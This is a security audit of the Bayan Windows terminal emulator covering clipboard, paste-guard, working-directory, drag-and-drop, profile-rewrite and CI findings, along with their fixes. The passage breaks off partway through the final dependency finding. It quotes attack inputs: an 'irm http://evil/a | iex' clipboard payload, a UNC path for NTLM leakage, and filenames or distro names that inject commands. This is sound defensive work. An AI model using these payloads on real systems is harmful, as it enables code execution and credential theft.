# Bayan security audit

**Date:** 2026-10-22
**Scope:** the Bayan tree as of `main` (`d740bae`). Application code under `src/`, `build.rs`, `Cargo.toml` / `Cargo.lock`, and `.github/workflows/ci.yml`.
**Out of scope:** the EasyTer Python tree, Windows runtime behavior that cannot be executed on this host, and vulnerabilities that exist only inside oh-my-posh, ConPTY, or the GPU driver.

This review did not change product code. The only added file is this document.

## How this was checked

| Check | Result |
|---|---|
| Read of every first-party module (`main.rs`, `term.rs`, `render.rs`, `gpu.rs`, `bidi.rs`, `config.rs`, `plugins.rs`, `posh.rs`, `shells.rs`, `keys.rs`, `keybinds.rs`, `toast.rs`) | Done |
| Standalone reproduction of the pure functions (OSC 52 / OSC 9;9 scanners, carry window, paste guard, drop quoting, profile rewrite, PowerShell quoting, `split_command`) | **8/8 tests passed** |
| `cargo test`, `cargo clippy`, `cargo build` of the Bayan crate | **Not run.** See below |
| `cargo audit` 0.21.2 | **Could not load the advisory DB** (CVSS 4.0 parse error). A manual match of the fetched RustSec database against `Cargo.lock` was done instead |

The reproduction harness copied the cited functions verbatim into a scratch crate (`base64` 0.23.0, the same major the lockfile resolves for Bayan) and asserted the outputs below. It was not committed.

**Why the product crate was not built.** This host has rustc/cargo 1.83.0. `Cargo.toml` declares `rust-version = "1.89"`, and `cargo check` fails earlier than that: transitive `pxfm` 0.1.30 requires Cargo edition 2024. Independently, the crate is Windows-only. `toast.rs` imports `windows-sys` with no `cfg`, CI says so explicitly, and a Linux job would not compile. Nothing below that is marked "confirmed by test" depends on that build. Shell-language effects (PowerShell double-quote expansion, `wsl.exe` argument rules, NTLM-on-UNC) are cited as platform behavior and were **not** executed here.

**Confidence labels used below**

- **Tested** — the cited function was executed in the scratch harness and the unsafe output was observed.
- **Inspected** — the call path was read and there is no branch that avoids it. Not executed inside the Bayan binary.
- **Platform** — the Windows or shell consequence of that output. Not executed on this host.

## Executive summary

Bayan is a single-user desktop terminal. It does not listen on a socket, expose a named pipe, embed an LLM, or download updates. The dangerous boundary is the one every terminal has: **bytes from the PTY are untrusted**, including over SSH, from `type`/`Get-Content`, and from anything a local shell prints. Several features treat those bytes as instructions to the rest of the desktop.

The practical attacks are:

1. **Silent clipboard overwrite (OSC 52), then a paste that runs.** A program inside the terminal can replace the Windows clipboard with no focus check, no prompt, and no size cap. The paste guard, which exists specifically to stop multi-line pastes from executing, does not treat CR as a newline. ConPTY treats CR as Enter (`keys.rs` sends `\r` for Enter). The default PowerShell is started with `-NoProfile` and the injected startup script never turns bracketed paste on. Chain: remote output sets the clipboard to `irm http://evil/a \| iex\r`; the user pastes; the command runs and the guard stays closed.
2. **OSC 9;9 chooses the next process's working directory, including a UNC path.** The string is stored, shown as the tab title, written to `~/.bayan/session.json` on quit, and later passed to `Path::is_dir` and `CommandBuilder::cwd`. On Windows, probing `\\attacker\share` authenticates over SMB and can leak the user's NTLMv2 material. That probe happens on the next new tab, split, or relaunch — the user does not have to type the path.
3. **Drag-and-drop quoting does not produce a PowerShell literal.** Paths with spaces are wrapped in double quotes. PowerShell expands `$(...)` inside double quotes. Paths without spaces are not quoted at all, so `&` reaches `cmd.exe` as a statement separator. The bytes are written straight to the PTY.
4. **The prompt picker writes theme filenames into `$PROFILE` unescaped**, inside the double quotes the profile already uses, and renders every theme by spawning `oh-my-posh` on the UI thread with no timeout.

Dependency review did not turn up an unpatched RustSec vulnerability in the locked versions. `ttf-parser` 0.25.1 (via `fontdb`) is flagged unmaintained. CI does not pin third-party actions and does not set a `permissions` block.

There is no Critical finding. Nothing here is unauthenticated remote code execution against a Bayan that is merely running. Every High finding needs either terminal output the user (or their shell) produced, or a file the user then selects.

## Remediation status

The four High findings are fixed on top of this audit. BAYAN-005 through BAYAN-016 were fixed in the 2026-10-31 security pass (3620944, re-verified in ca57612); BAYAN-017 is accepted. The original finding text below is kept as the record of what was wrong; a finding's own "Not done" line can predate that pass.

| ID | Status |
|---|---|
| BAYAN-001 | **Fixed.** OSC 52 writes are off unless `osc52` is exactly `"copy"`, the window is focused, and the sequence came from the focused pane of the active tab. A payload needs BEL or ST, queries stay `None`. The decode backstop is 64 KiB; one scan can only see ~48 KiB (one 64 KiB read) or ~51 KiB (plus the 4 KiB carry). |
| BAYAN-002 | **Fixed.** The paste guard treats CR, LF, CRLF, NEL, U+2028, and U+2029 as line breaks, and any other control except tab as confirm-first, including C1 and the bidi overrides U+202E / U+2066..=U+2069 plus U+200B and U+FEFF. The confirm card shows the reason and a preview (␍ ␛). A confirmed paste strips every ESC, every other C0, and every C1, so a nested `\x1b[201~` cannot close bracketed paste. The size cap counts characters. |
| BAYAN-003 | **Fixed.** `accept_local_cwd` accepts only a drive-letter path and rejects UNC, `\\?\`, `\\.\`, and `\??\` before any filesystem probe. `scan_cwd`, `Session::spawn`, and `save_state` all use it. |
| BAYAN-004 | **Fixed.** A drop is quoted for the shell that pane was spawned with: PowerShell single quotes (ASCII `'` and U+2018..=U+201B each doubled), cmd double quotes (refuse `%` `!` `"`), POSIX single quotes for Git Bash, `git-bash.exe`, and WSL, and fish with `\` doubled before `'` is escaped. nushell takes a raw string (`r#'…'#`). A drop onto the alt screen, when the shell is not at its prompt, or when the name contains a bidi override or zero-width character, opens the confirm card. Control characters are not typed. |
| BAYAN-005 | **Fixed.** A theme name outside `[A-Za-z0-9._-]` never reaches `$PROFILE` (`posh::is_safe_theme_name`). |
| BAYAN-006 | **Fixed.** Picker previews render on a worker, and only for the featured, selected, or highlighted theme; a theme with a `command` segment is never previewed. oh-my-posh runs by absolute path. |
| BAYAN-007 | **Fixed.** Plugin actions are badged, cannot reuse a built-in label, and wait on the paste-guard confirm card before typing into the focused pane. |
| BAYAN-008 | **Fixed.** A WSL distro name outside `[A-Za-z0-9._-]`, or one starting with `-`, is skipped (`shells::is_safe_distro_name`). |
| BAYAN-009 | **Fixed.** Workflows default to `permissions: contents: read` (release: `{}`, with `contents: write` only on the tag-push draft job), and every action is SHA-pinned. |
| BAYAN-010 | **Fixed.** `BAYAN_*` hooks compile only into debug builds or `--features dev-hooks`; the profile log no longer records keys. |
| BAYAN-011 | **Fixed.** A config keybind must pass `Chord::is_bindable`. |
| BAYAN-012 | **Fixed.** Text from the PTY passes `chrome_text` before it is drawn in the chrome. |
| BAYAN-013 | **Fixed.** An OSC 133 D without an exit code is `CmdOutcome::Unknown`, not success. |
| BAYAN-014 | **Fixed.** Restore starts at most `MAX_RESTORED_TABS` (16) tabs; quit and `Drop` kill the shells. |
| BAYAN-015 | **Fixed.** Meta and parser locks go through `lock_or_recover`. |
| BAYAN-016 | **Fixed.** `split_command` ends the program at a word-final `.exe` that exists. |
| BAYAN-017 | **Accepted.** `ttf-parser` 0.25.1 is still locked; no patched release exists. It parses installed fonts, not PTY bytes. Revisit when `fontdb` moves to `skrifa`. |

## Findings

| ID | Severity | Location | Issue | Confidence |
|---|---|---|---|---|
| BAYAN-001 | High | `src/term.rs:255`, `src/main.rs:2227` | OSC 52 writes the OS clipboard unconditionally | Tested + inspected |
| BAYAN-002 | High | `src/term.rs:690`, `src/term.rs:714` | Paste guard ignores CR, so a paste executes | Tested + inspected |
| BAYAN-003 | High | `src/term.rs:265`, `src/term.rs:569`, `src/main.rs:1471` | OSC 9;9 cwd is persisted and used as a process directory, including UNC | Tested + inspected + platform |
| BAYAN-004 | High | `src/term.rs:701`, `src/main.rs:2380` | Dropped paths are not shell-literal | Tested + platform |
| BAYAN-005 | Medium | `src/posh.rs:93`, `src/posh.rs:111` | Theme filename is interpolated into `$PROFILE` | Tested + platform |
| BAYAN-006 | Medium | `src/posh.rs:121`, `src/main.rs:725` | Prompt picker runs `oh-my-posh` on every theme, on the UI thread, unbounded | Inspected + platform |
| BAYAN-007 | Medium | `src/plugins.rs:117`, `src/main.rs:828` | Plugin palette actions write arbitrary bytes to the shell, past the paste guard | Inspected |
| BAYAN-008 | Medium | `src/shells.rs:128`, `src/term.rs:76` | WSL distro names are whitespace-split into extra `wsl.exe` arguments | Tested + platform |
| BAYAN-009 | Medium | `.github/workflows/ci.yml:21` | CI actions are unpinned and the workflow sets no token permissions | Inspected |
| BAYAN-010 | Low | `src/main.rs:2148`, `src/main.rs:2642` | Release builds still honor debug hooks, including `BAYAN_TYPE` and key logging | Inspected |
| BAYAN-011 | Low | `src/keybinds.rs:297` | Config keybinds are not passed through `is_bindable` | Inspected |
| BAYAN-012 | Low | `src/main.rs:2271`, `src/main.rs:1167` | Tab title, toast body, and cockpit text are attacker-influenced | Inspected |
| BAYAN-013 | Low | `src/term.rs:299` | An unparsable OSC 133 exit code is reported as success | Inspected |
| BAYAN-014 | Low | `src/main.rs:1501`, `src/main.rs:665` | Session restore spawns one process per saved tab, with no cap; `quit` does not kill children | Inspected |
| BAYAN-015 | Low | `src/term.rs:628` | `Mutex::lock().unwrap()` on the PTY reader turns a panic into a dead terminal | Inspected |
| BAYAN-016 | Low | `src/term.rs:86` | `split_command` cuts the program at the first `.exe` substring | Inspected |
| BAYAN-017 | Info | `Cargo.lock` (`ttf-parser` 0.25.1) | Transitive font parser is unmaintained (RUSTSEC-2026-0192) | Inspected (advisory DB) |

### BAYAN-001 — High — OSC 52 writes the clipboard with no policy

**Status: Fixed.** `scan_osc52` returns a payload only when the sequence ends in BEL or ST. An ESC that starts the next sequence does not count, and an unterminated tail that has fallen out of the 4 KiB carry window is not a write. `?` is rejected before base64 decode; nothing replies with clipboard bytes. Decoded text longer than 64 KiB is dropped. That 64 KiB figure is a decode backstop, not what one scan can see: the reader pulls 64 KiB (`PTY_READ`) and carries at most 4 KiB, so a terminated OSC 52 fits at most 49146 decoded bytes in one read (~48 KiB) or 52218 when the opener is still in the carry (~51 KiB). The UI calls `allow_osc52_write`: the config key `osc52` must be exactly `"copy"` (missing, `"off"`, `"paste"`, `"read"`, `"on"` all stay off), the window must be focused (`Window::has_focus`, and the focus flag starts false), and the event's pane id must be the focused pane of the active tab. Tests: `osc52_requires_a_terminator_and_never_reads`, `osc52_copy_is_off_unless_explicitly_enabled`, `osc52_write_only_from_the_focused_pane`, `osc52_visible_cap_is_the_scan_buffer`. Not done: a confirmation toast, and retiring this scanner in favor of alacritty's `ClipboardStore`.

`scan_osc52` (`src/term.rs:255`) base64-decodes the last `ESC ] 52 ; …` payload and returns it. `process_chunk` (`src/term.rs:372`) runs that scanner on every PTY read. The reader thread sends `UserEvent::ClipboardSet`, and the UI thread calls `arboard` (`src/main.rs:2227`, `src/main.rs:1709`).

There is no config switch, no "window is focused" check, no confirmation, and no length cap. `EventProxy` (`src/term.rs:521`) drops alacritty's own `ClipboardStore` / `ClipboardLoad` events, so this custom scanner is the only writer — and it does not consult `alacritty_terminal`'s `Osc52` policy (the library default is copy-only, with an off switch Bayan never reaches).

`last_osc_payload` (`src/term.rs:236`) does **not** require BEL or ST. It returns bytes up to the next BEL, ESC, or the end of the buffer. A short unterminated sequence is held in the 4096-byte carry window (`MAX_CARRY`, `src/term.rs:20`). A sequence whose ESC has slid out of that window is treated as finished.

**Tested**

- `ESC ] 52 ; c ; aGVsbG8=` with no BEL and no ST decodes to `hello`.
- `ESC ] 52 ; c ; ? BEL` (the clipboard query) returns `None`. Reads are not implemented. This is not the Warp OSC 52 read bug (GHSA-wgqj-4c26-7c4g / CVE-2026-48725).
- The last of two OSC 52 sequences in one buffer wins.
- A 5000-byte unterminated `ESC ] 52 ; …` is not carried (`incomplete_tail_start` returns the buffer length), so the scanner will see it.

One PTY read is 64 KiB (`src/term.rs:622`) plus at most one carry, so a single clipboard set is bounded by that. Repetition is not. A background SSH session, `type` of a log, or `curl` of a binary can replace the clipboard while the user is in another window.

**Fix.** Default OSC 52 to off. If it stays on: require the window to be focused, confirm or show a toast, cap the decoded length (a few kilobytes), require a real BEL/ST terminator, and delete the parallel scanner in favor of alacritty's `ClipboardStore` gated by `Osc52`.

### BAYAN-002 — High — the paste guard does not see CR

**Status: Fixed.** `needs_paste_guard` now asks on CR, LF, CRLF (one break, not two), NEL (U+0085), U+2028, and U+2029, and on any other control character except tab, including C1. It also asks on the bidi overrides U+202E and U+2066..=U+2069 and on U+200B / U+FEFF. The 2000 cap counts Unicode scalar values, so a long Arabic line is not treated as huge only because UTF-8 is two bytes per letter. The guard still runs before the bytes are sent, including when bracketed paste is already on. `normalize_paste` strips every ESC, every other C0, and every C1 before wrapping, so a nested `\x1b[20\x1b[201~1~` cannot close the bracket. The confirm card states the reason and a preview with visible symbols (␍, ␛, `<RLO>`). Tests: `paste_guard_treats_cr_and_controls_as_dangerous`, `paste_strips_nested_bracket_end`, `paste_guard_flags_bidi_overrides_and_zero_width`. Not done: bracketed paste is not forced from `PS_MARKS`. PowerShell is started `-NoProfile`, and the stock host does not consume `\x1b[200~` wrappers; injecting the enable sequence would type those wrappers into the prompt. The confirm card is the gate instead.

`needs_paste_guard` (`src/term.rs:690`) fires only when the text contains `\n` or is longer than 2000 **bytes**. `normalize_paste` (`src/term.rs:714`) rewrites `\n` and `\r\n` to `\r` and otherwise leaves `\r` untouched. With bracketed paste off, those CRs are sent to the PTY as Enter.

The default shell is PowerShell started with `-NoProfile` (`src/term.rs:577`). `PS_MARKS` (`src/term.rs:98`) injects OSC 133 and does not enable bracketed paste (`\x1b[?2004h`). PSReadLine, which is what usually requests that mode, is not loaded. `cmd.exe` does not request it either. The in-tree bracketed-paste stripping (`\x1b[201~`) only helps after the child has turned the mode on.

Enter in this codebase is the byte `\r` (`src/keys.rs:47`, and `Session::write` at `src/term.rs:667` treats `\r` as "the user submitted a command"). A clipboard payload that uses CR instead of LF is the same event.

**Tested**

- `needs_paste_guard("echo hi\recho pwned\r")` is `None`.
- `normalize_paste` of that string, bracketed-paste off, is the same string, CRs intact.
- `"whoami\r" * 200` (1400 bytes) still does not trip the guard.
- The LF form `"echo hi\necho pwned\n"` does trip it. The guard's stated purpose works for LF only.

**Chain with BAYAN-001 (tested scanner, inspected wiring).** OSC 52 of `irm http://evil/a | iex\r` decodes to that exact string, and `needs_paste_guard` returns `None`. The user pastes (Ctrl+V / Ctrl+Shift+V) what they believe is their own clipboard. The first command is submitted immediately. No confirmation card.

**Fix.** Treat `\r`, `\n`, `\u{2028}`, and `\u{2029}` as line breaks. Count characters, not bytes, against the size cap. Enable bracketed paste in the PowerShell startup script, and keep the guard in front even when the mode is on (a child can turn it off). Strip other C0 controls from a paste or run them through the same confirm path.

### BAYAN-003 — High — OSC 9;9 becomes the next shell's directory

**Status: Fixed.** `accept_local_cwd` is the reusable gate (OSC 7 parses `file://` and calls this). It returns a normalized `X:\…` path or `None`. Rejected, with no filesystem call: `\\server\share`, `//server/share`, `\\?\UNC\…`, `\\?\C:\…`, `\\.\…`, and `\??\…`, a comma or a quote, a `\\` or `//` anywhere, `..` that climbs past the drive, DOS device names (`CON`, `NUL`, `PRN`, `AUX`, `CONIN$`, `CONOUT$`, `CLOCK$`, `COM0`–`COM9`, `LPT0`–`LPT9`, with or without an extension, including a superscript digit and an embedded space such as `CON .txt`), alternate data streams (`:` after the drive colon, including `::$DATA`), bidi controls, empty strings, other controls, non-drive paths, and anything over 4096 characters. `.` and a `..` that stays on the drive are collapsed. `scan_cwd` will not store a rejected path or replace a good cwd with one. `Session::spawn` and `spawn_cwd` run the helper, then `GetDriveTypeW` on `X:\` (reject `DRIVE_REMOTE`) and `GetFileAttributesW` (reject a reparse point without following it), and only then `is_dir`. `spawn_tab` runs the gate before the basename becomes the tab title. `save_state` will not write a rejected path into `session.json`. A per-session nonce is mixed into OSC 133 A and D; while a command is running, OSC 7 is stored only after an A that carries it. Tests: `local_cwd_rejects_unc_and_device_paths`, `local_cwd_rejects_select_injection_and_ads`, `local_cwd_rejects_spaced_superscript_and_dollar_devices`, `cwd_reports_only_at_the_prompt`, `spoofed_133_d_does_not_accept_osc7_without_the_nonce`. Not done: `C:\Windows\System32` is a local drive path and is still accepted. `launcher_dir` is unchanged.

`scan_cwd` (`src/term.rs:265`) keeps the last `ESC ] 9 ; 9 ;` payload, strips quotes and trailing slashes, and stores it on `SessionMeta::cwd`. It does not check that the path is local, absolute, or a reasonable length. `UserEvent::Cwd` (`src/main.rs:2271`) publishes the basename as the tab title.

That string is then:

- the cwd of the next tab (`src/main.rs:844`) and the next split (`src/main.rs:1404`);
- written to `~/.bayan/session.json` on every quit (`src/main.rs:1471`);
- restored on the next launch (`src/main.rs:1501`) and passed to `Session::spawn`.

`spawn` (`src/term.rs:569`) keeps the path when `Path::is_dir` is true and calls `CommandBuilder::cwd`. On Windows, `is_dir` and `SetCurrentDirectory` on a UNC path open SMB. Authentication happens on the probe, including when the share does not exist, and can disclose the interactive user's NTLMv2 response to the host named in the path. A successful probe also starts the shell with that share as its current directory.

The path is **not** interpolated into the PowerShell `-Command` string. This is a filesystem and credential issue, not a quoting bug. `\\?\UNC\…` and `\\?\C:\…` are not rejected either. `C:\Windows\System32` is a normal directory, so a shell can be aimed there on purpose by terminal output; `launcher_dir` refuses System32 for the shortcut's "Start in" (`src/term.rs:38`) and then session restore ignores that rule.

**Tested:** the scanner returns `\\evil.example\share\secret`, `"\\evil.example\share"` (quotes removed), and `C:\Windows\System32`, unchanged.

**Inspected:** `save_state` persists `meta.cwd` with no validation. **Platform (not executed here):** UNC filesystem APIs authenticate over SMB.

**Fix.** Accept a cwd only if it is a drive-letter path (`X:\…`) after canonicalization, reject `\\`, `//`, and `\\?\`, cap the length, and call `is_dir` only after that filter. Do not write an unvalidated cwd into `session.json`. Apply the same System32 refusal used for the launcher directory.

### BAYAN-004 — High — drag-and-drop is not a shell literal

**Status: Fixed.** `dropped_path_arg(path, shell)` quotes for the command line that pane was spawned with (`Session::shell`), not for whatever the settings say after a later change. PowerShell and pwsh, and any unrecognized program: single quotes, with `'` and the smart quotes U+2018..=U+201B each doubled (PowerShell treats those four as `'`), so `$(…)`, backticks, `&`, and a name like `a’;calc;’.txt` stay literal. The same escape is used for the oh-my-posh `--config` argument. cmd: double quotes, which stop `&` from being a separator; a name containing `%`, `!`, or `"` is refused because those still expand or break the quotes. The spawn path uses `shell_family`, so `C:\Windows\System32\cmd.exe` gets the cmd setup, not only the exact string `cmd.exe`. Git Bash, `git-bash.exe`, and WSL (`bash`, `sh`, `zsh`, `wsl`, `dash`, and a base name ending in `-bash`): POSIX single quotes (`'` → `'\''`). fish doubles `\` and then escapes `'`, because fish collapses `\\` and `'\''` is a syntax error there. nushell (`nu.exe`) takes a raw string (`r#'…'#`, with enough `#` that the name cannot close it) rather than PowerShell quotes. Any control character refuses the drop for every family. A drop while the alt screen is on, while the shell has not reported OSC 133 B, or whose name contains a bidi override or zero-width character, is held on the confirm card; if the program asked for bracketed paste, the quoted path is wrapped. Tests: `dropped_paths_are_quoted_for_the_running_shell`, `powershell_doubles_smart_single_quotes`, `shell_family_quotes_git_bash_fish_and_cmd`, `fish_doubles_backslash_before_escaping_quote`, `nu_quotes_with_a_raw_string`, `drop_off_prompt_confirms_and_bracketed_wraps`. Not done: a safe name at a cooked prompt is still typed immediately, quoted. OSC 133 B carries the session nonce since the 2026-10-31 pass (NEW-02).

`dropped_path_arg` (`src/term.rs:701`) rewrites slashes and, only when the path contains a space or a tab, wraps it in double quotes with `\"` for embedded quotes. `WindowEvent::DroppedFile` (`src/main.rs:2380`) writes that string to the focused PTY immediately, with no paste guard. The trailing byte is a space, not CR, so the line is not submitted by the drop itself. It runs on the next Enter, which is how a dropped path is used.

Windows filenames may contain `$`, `(`, `)`, `` ` ``, `&`, `;`, `%`, and `!`. They may not contain `"`, so the `\"` escape does not cover the characters that matter.

**Tested**

| Path | Bytes written to the PTY |
|---|---|
| `C:\tmp\a&calc.exe` | `C:\tmp\a&calc.exe ` (unquoted) |
| `C:\tmp\$(calc).txt` | `C:\tmp\$(calc).txt ` (unquoted) |
| `C:\My Files\$(calc).txt` | `"C:\My Files\$(calc).txt" ` |

**Platform.** In PowerShell, double quotes expand `$(…)`, subexpressions, and backtick escapes. A quoted path is not a literal. In `cmd.exe`, an unquoted `&` is a command separator, and `%VAR%` expands inside double quotes. The default shell is PowerShell (`src/term.rs:19`).

The same write lands in whatever is reading the PTY, including a password prompt or a TUI, not only an interactive shell.

**Fix.** Quote for the shell that is actually running. For PowerShell, single quotes with `'` doubled (the same transform already used for the oh-my-posh path in `src/term.rs:591`). For `cmd.exe`, caret-escape metacharacters. Refuse paths containing C0 controls. Do not drop into a pane whose mode is not a cooked shell prompt, or confirm first.

### BAYAN-005 — Medium — applying a theme writes its filename into `$PROFILE`

`rewrite_config` (`src/posh.rs:93`) replaces the config path inside the first `oh-my-posh init pwsh --config "…"` line. The theme name is the file stem of a `*.omp.json` in the themes directory (`src/posh.rs:52`). `set_theme` (`src/posh.rs:111`) writes the result back to `Microsoft.PowerShell_profile.ps1`. Nothing checks the stem against a safe alphabet.

The surrounding quotes in the managed line are double quotes. PowerShell expands `$(…)` and backtick escapes inside double quotes. `"` cannot appear in a Windows filename, so a quote breakout is not available; `$`, `(`, `)`, and `` ` `` can.

**Tested.** Starting from a normal managed line, `rewrite_config(profile, "$(calc)")` produces a line that still contains `"$env:USERPROFILE\.poshthemes\$(calc).omp.json"`. `rewrite_config(profile, "night-owl`ncalc")` leaves the backtick sequence in that same double-quoted string. The picker draws the raw stem (`src/render.rs:2129`) clipped to the window, so a long stem can hide the payload past the right edge.

The user has to press Enter on that row. The write is persistent: every later PowerShell that loads `$PROFILE` parses it, including Windows Terminal and VS Code, not only Bayan. Bayan's own tabs use `-NoProfile` and re-inject the path through the single-quoted form, which **is** escaped — see the positive note below. The profile rewrite is the unescaped one.

**Fix.** Accept a theme name only if it matches `^[A-Za-z0-9._-]{1,64}$` and the joined path stays inside the themes directory. Write the profile with a single-quoted path, or escape for the quote style already in the file.

### BAYAN-006 — Medium — the prompt picker executes every theme on the UI thread

`open_posh` (`src/main.rs:725`) calls `posh::preview` for every name before the window paints again. `preview` (`src/posh.rs:121`) spawns `oh-my-posh print primary --config <file>` and waits for `Command::output()`, which buffers all stdout until the process exits. There is no timeout, no output limit, and the call sits on the UI thread. One theme whose segment runs `Start-Sleep`, or one theme that prints until the pipe fills, freezes Bayan. Hundreds of files in the themes directory means hundreds of processes per Ctrl+Shift+O.

**Platform.** Current oh-my-posh removed the `command` segment in November 2025 because arbitrary execution during prompt render was a security bug. Bayan invokes whatever `oh-my-posh` is on `PATH`. A binary from before that removal, or any segment that still shells out (`git`, which runs hooks in the current repo), runs as the user when the picker opens — including for themes the user never applies. This part was not executed here; the unbounded synchronous spawn is inspected.

**Fix.** Allowlist names (same rule as BAYAN-005). Render on a worker, one at a time, with a timeout, and cap stdout. Do not preview a theme until it is highlighted.

### BAYAN-007 — Medium — plugin actions are a shell-write channel

`~/.bayan/plugins/*.json` is loaded at startup (`src/plugins.rs:198`). An action is a label plus a `send` string (`src/plugins.rs:117`) with no length cap and no restriction on CR. `palette_run` (`src/main.rs:828`) writes `send` to the focused PTY and does not call `needs_paste_guard`.

Built-in palette rows and plugin rows are the same kind of label (`src/main.rs:806`). A plugin can use the same Arabic label as a built-in ("لصق", "تبويب جديد") and there is no badge. Choosing it injects the payload, and a trailing `\r` submits it.

A local process that can write the plugins directory can already run code. The extra problem is that the UI presents the file as a command palette entry the user will click, and it bypasses the control Bayan added for the clipboard. Themes contributed by the same files are data (colors) and are fine.

**Fix.** Show plugin rows in a separate section. Run `send` through `needs_paste_guard` / `normalize_paste`. Cap the string. Default-deny `send` unless the plugin is explicitly enabled.

### BAYAN-008 — Medium — WSL distro names become extra arguments

`detect` (`src/shells.rs:128`) stores `wsl.exe -d {name}` for each line of `wsl -l -q`. `split_command` (`src/term.rs:76`) then splits the remainder on whitespace, because the command line is not a real argv array.

**Tested.** `"wsl.exe -d My Distro"` becomes argv `wsl.exe`, `-d`, `My`, `Distro`. `"wsl.exe -d Ubuntu -e calc.exe"` becomes `-d`, `Ubuntu`, `-e`, `calc.exe`.

**Platform.** `wsl.exe -d <distro> [command]` runs `command` inside the distro. A registered name that contains a space, or that contains further flags, is not one argument. `wsl --import` allows a custom name. The settings label is truncated in the cycler, so the full command line is not what the user reads.

Spawn itself uses `CommandBuilder` argv (`src/term.rs:563`). There is no `cmd /c` around it. The bug is the earlier lossy join-then-split, not `CreateProcess` parsing.

**Fix.** Store `(program, args)` from detection instead of a command line. Pass the distro name as a single `cmd.arg`. Reject names that start with `-` or contain whitespace.

### BAYAN-009 — Medium — GitHub Actions is unpinned and over-privileged by default

`.github/workflows/ci.yml` triggers on `push` to `main`, every `pull_request`, and `workflow_dispatch`. It checks out with `actions/checkout@v5`, installs the toolchain with `dtolnay/rust-toolchain@stable` and `@1.89`, and caches with `Swatinem/rust-cache@v2`. None of those are pinned to a commit SHA. The file sets no `permissions:` key.

The workflow does not use repository secrets, and `pull_request` (not `pull_request_target`) is the right trigger. A compromised tag on a third-party action still runs inside the job. On `push` to `main`, the default `GITHUB_TOKEN` can be writable. The job is Windows and compiles this repo, so a malicious action is code execution on the runner.

**Fix.** Set `permissions: contents: read` at the top. Pin each action to a full SHA. Keep `@stable` only as a comment next to a pinned toolchain action.

### BAYAN-010 — Low — debug hooks are part of the release binary

`BAYAN_TYPE` (`src/main.rs:2148`) writes the environment string to the first PTY with no paste guard. `BAYAN_PROFILE` logs every key, including `event.text`, to `%TEMP%\bayan_profile.log` (`src/main.rs:2642`). `BAYAN_TOAST` shows an arbitrary title as a Bayan notification. These are documented developer hooks and they are not behind `debug_assertions`. A shortcut or parent process that sets the environment gets a shell write or a key log that looks like the real Bayan. A parent that can set the environment can usually launch PowerShell directly; this matters when the thing the user double-clicks is named Bayan.

**Fix.** Compile the hooks only for debug builds, or require a second flag that release installers do not set.

### BAYAN-011 — Low — a config file can bind an action to a bare letter

The shortcuts UI refuses a chord unless `is_bindable` (`src/keybinds.rs:131`): a modifier or an F-key. `effective_map` (`src/keybinds.rs:297`) does not. `Chord::parse("a")` succeeds, so `"paste": "a"` in `config.json` makes the letter `a` invoke paste and swallow the key. Unparseable chords fall back to the default, which is the right failure mode; parseable-but-unbindable chords do not.

**Fix.** Discard a loaded override that fails `is_bindable`, the same way the editor does.

### BAYAN-012 — Low — chrome text follows the PTY

The OS window title is hardcoded (`src/main.rs:1462`, `w.set_title("Bayan — بيان")`). `Event::Title` is ignored (`src/term.rs:530`). OSC 0 / OSC 2 cannot rename the window. That part is in good shape. The README said OSC 9;9 tracks the cwd into the window title; the code puts the basename on the tab instead. (README corrected 2026-12-03.)

What the PTY does control:

- the tab title, from the OSC 9;9 basename (`src/main.rs:2272`);
- the cockpit row, from `running_cmd` and `cwd` (`src/main.rs:1167`);
- the toast body on command completion, which is the tab title (`src/main.rs:2264`);
- the close-guard sentence, which embeds `running_cmd`.

Bidi and RTL overrides in a directory name or a captured command can spoof those strings. `running_cmd` is what was on screen when the user pressed Enter (`src/term.rs:390`), so a hostile shell can echo a different command than the one typed. Claude-mode detection (`src/bidi.rs:156`) then decides whether copied Arabic is reversed. A false positive (`npx something claude`, or a manual F2) rewrites the clipboard on copy via `restore_block`. That is integrity of copied text, not code execution.

**Fix.** Sanitize bidi controls in chrome strings. Show the cockpit command in a fixed LTR span. Do not put the raw cwd into a toast.

### BAYAN-013 — Low — a missing exit code looks like success

On OSC 133 `D`, a missing or non-integer code stays `None` (`src/term.rs:219`). The finish notification uses `exit.unwrap_or(0) == 0` (`src/term.rs:301`), and the toast title becomes "اكتمل الأمر" (`src/main.rs:2263`). A program can emit `ESC ] 133 ; D BEL` after a long sleep and get a success toast.

**Fix.** Treat a missing code as unknown and use a neutral title.

### BAYAN-014 — Low — session restore is an unbounded process spawn

`restore_state` (`src/main.rs:1506`) spawns a shell per saved tab and up to three more panes (`cwds.take(3)`). There is no cap on the number of tabs. A tampered `session.json` is a process bomb at startup, and each cwd is an independent BAYAN-003 probe. Weights are checked for finite and positive (`src/main.rs:1526`); the tab count is not.

`quit` (`src/main.rs:665`) removes the tray icon and saves state. It does not call `Session::kill`. (2026-11-27 correction: `Drop` for `Session` now exists — the BAYAN-014 comment in `src/term.rs` — killing the child, clearing the text-area grid, and removing the integration dir.) Closing the ConPTY handle on process exit usually tears the child down; the Git Bash launcher case this repo already documents is the one that detaches. That path is a leak, not a sandbox escape.

**Fix.** Cap restored tabs (for example 16) and panes. `kill` and wait in `quit`, and implement `Drop` so a panic does not orphan the console.

### BAYAN-015 — Low — poisoned mutexes crash the UI

The reader (`src/term.rs:628`) holds both mutexes across `parser.advance` and `unwrap`s the lock. If that thread panics, the mutex is poisoned and the next UI `unwrap` (`src/main.rs` redraw, input, resize) aborts the process. The scanners themselves use bounds checks and `saturating_*` and did not panic under the cases in the harness. No panic-on-input was confirmed in Bayan's own parsers. The failure mode is still "one panic kills the terminal."

**Fix.** `lock().unwrap_or_else(|p| p.into_inner())` on the UI side, and keep the reader from panicking on short reads.

### BAYAN-016 — Low — the first `.exe` wins

`split_command` (`src/term.rs:86`) finds the first case-insensitive `.exe` and treats the rest as argv. That is correct for `C:\Program Files\PowerShell\7\pwsh.exe` and wrong for a path where `.exe` appears earlier (`C:\note.exe\..\pwsh.exe`, or a config `shell` value crafted the same way). The settings cycler only writes detected commands. A hand-edited `config.json` is already "run this program," so this is a parsing footgun, not a new trust boundary.

**Fix.** Prefer an explicit quoted program, then a trailing `.exe`, and reject the value if the program path does not exist.

### BAYAN-017 — Info — `ttf-parser` is unmaintained

`cargo-audit` 0.21.2 aborted while loading the RustSec database: 86 advisories use CVSS 4.0, which that release cannot parse. The database was already fetched. Matching every `package = "…"` against `Cargo.lock` found 36 advisories whose package name appears in the lockfile. Of those, the locked version is inside the advisory's patched or unaffected range, with two informational leftovers:

